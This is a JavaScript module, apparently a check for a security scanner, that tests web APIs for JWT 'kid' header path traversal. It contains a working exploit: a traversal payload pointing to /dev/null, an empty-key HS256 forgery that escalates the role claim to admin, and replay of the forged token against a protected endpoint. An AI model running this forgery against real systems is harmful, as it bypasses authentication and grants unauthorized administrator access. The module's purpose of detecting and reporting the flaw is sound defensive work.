'use strict';

const crypto = require('node:crypto');
const util = require('../util');

/**
 * JWT `kid` header injection (path traversal to a chosen key).
 *
 * The server takes `kid` from the token header and joins it to a key directory.
 * `../../../../dev/null` resolves to an empty file, and HMAC accepts an empty
 * key, so the attacker signs the token themselves. This is a full auth bypass,
 * not a parsing curiosity.
 */
module.exports = {
  id: 'jwt-kid',
  name: 'JWT kid path traversal',
  category: 'API',
  severity: 'Critical',
  description: 'Fetches a legitimate token, replaces the kid header with a traversal to an empty file, signs the result with an empty HMAC key, and replays it at the protected endpoint. Acceptance means the signature is being verified with a key the attacker selected.',
  tags: ['jwt', 'auth-bypass', 'api', 'path-traversal'],
  params: [
    { name: 'tokenPath', label: 'Token endpoint', default: '/jwt/token-kid', placeholder: '/api/token' },
    { name: 'adminPath', label: 'Protected endpoint', default: '/jwt/admin-kid', placeholder: '/api/admin' },
    { name: 'kidPayload', label: 'kid payload', default: '../../../../dev/null', help: 'A traversal that resolves to an empty or known file' },
    { name: 'roleField', label: 'Role claim', default: 'role' },
    { name: 'adminValue', label: 'Admin value', default: 'admin' },
  ],
  async run(ctx) {
    const tokenPath = String(ctx.params.tokenPath || '/jwt/token-kid');
    const adminPath = String(ctx.params.adminPath || '/jwt/admin-kid');
    const kidPayload = String(ctx.params.kidPayload || '../../../../dev/null');
    const roleField = String(ctx.params.roleField || 'role');
    const adminValue = String(ctx.params.adminValue || 'admin');

    const tokenRes = await ctx.http(tokenPath);
    if (!tokenRes.ok) { ctx.log(`token request failed: ${tokenRes.error}`); return; }
    const match = /eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*/.exec(String(tokenRes.body || ''));
    if (!match) { ctx.log('no JWT in the token response'); return; }
    const decoded = util.decodeJwt(match[0]);
    if (!decoded) { ctx.log('token did not decode'); return; }
    ctx.log(`legit token alg=${decoded.header.alg} kid=${decoded.header.kid || '-'}`);

    /* The forged signature is HMAC over the new header and payload with an
       empty key. A server that opens the file named by kid accepts it. */
    const forged = util.signHs256(
      { ...decoded.payload, [roleField]: adminValue },
      '',
      { alg: 'HS256', typ: 'JWT', kid: kidPayload },
    );

    const res = await ctx.http(adminPath, { headers: { Authorization: `Bearer ${forged}` } });
    if (!res.ok) { ctx.log(`admin request failed: ${res.error}`); return; }
    const body = String(res.body || '');
    const rejected = res.status === 401 || res.status === 403 || /invalid|unauthorized|forbidden|bad signature/i.test(body);
    ctx.log(`kid traversal → ${res.status} accepted=${!rejected}`);
    if (rejected) return;

    /* Control: does the endpoint verify signatures at all? A token with a random
       key and NO kid traversal must be rejected. If it is accepted, the server
       is not checking signatures and "kid traversal" is the wrong claim - the
       real bug is broader. Without this the traversal gets blamed for a route
       that simply has no verification. */
    const decoy = util.signHs256(
      { ...decoded.payload, [roleField]: adminValue },
      crypto.randomBytes(32).toString('hex'),
      { alg: 'HS256', typ: 'JWT' },
    );
    const decoyRes = await ctx.http(adminPath, { headers: { Authorization: `Bearer ${decoy}` } });
    const decoyAccepted = decoyRes.ok && decoyRes.status < 300
      && !/invalid|unauthorized|forbidden|bad signature/i.test(String(decoyRes.body || ''));
    ctx.log(`control: random-key token → ${decoyRes.status || decoyRes.error} accepted=${decoyAccepted}`);
    if (decoyAccepted) {
      ctx.control('control:unrelated-token-also-accepted');
      ctx.finding({
        severity: 'Critical',
        title: 'JWT signature not verified at all (any forged token accepted)',
        endpoint: decoyRes.url,
        payload: 'alg:HS256 + random secret, no kid',
        confidence: 'confirmed',
        evidence: {
          kidTraversalStatus: res.status,
          decoyStatus: decoyRes.status,
          note: 'A random-key token with no kid traversal reached the protected response, so signatures are not verified. Report this, not the narrower kid claim.',
          sample: String(decoyRes.body || '').slice(0, 400),
        },
        remediation: 'Verify every token signature before trusting any header, including kid. Fail closed when the key cannot be resolved.',
      });
      return;
    }
    /* Earned: the endpoint does verify, and it accepted the traversal-signed
       token anyway - which is what makes this a kid bug. */
    ctx.control('control:random-secret-token-rejected');

    ctx.finding({
      severity: 'Critical',
      title: `JWT kid traversal accepted: ${adminValue} token signed with an empty key`,
      endpoint: res.url,
      param: 'kid',
      payload: kidPayload,
      confidence: 'confirmed',
      evidence: {
        status: res.status,
        originalKid: decoded.header.kid || null,
        kidPayload,
        role: adminValue,
        decoyRejected: decoyRes.status || decoyRes.error,
        sample: body.slice(0, 400),
      },
      remediation: 'Never build a key path from a token header. Map kid to a fixed key set, reject path separators and traversal, and fail closed when the file is missing or empty.',
    });
  },
};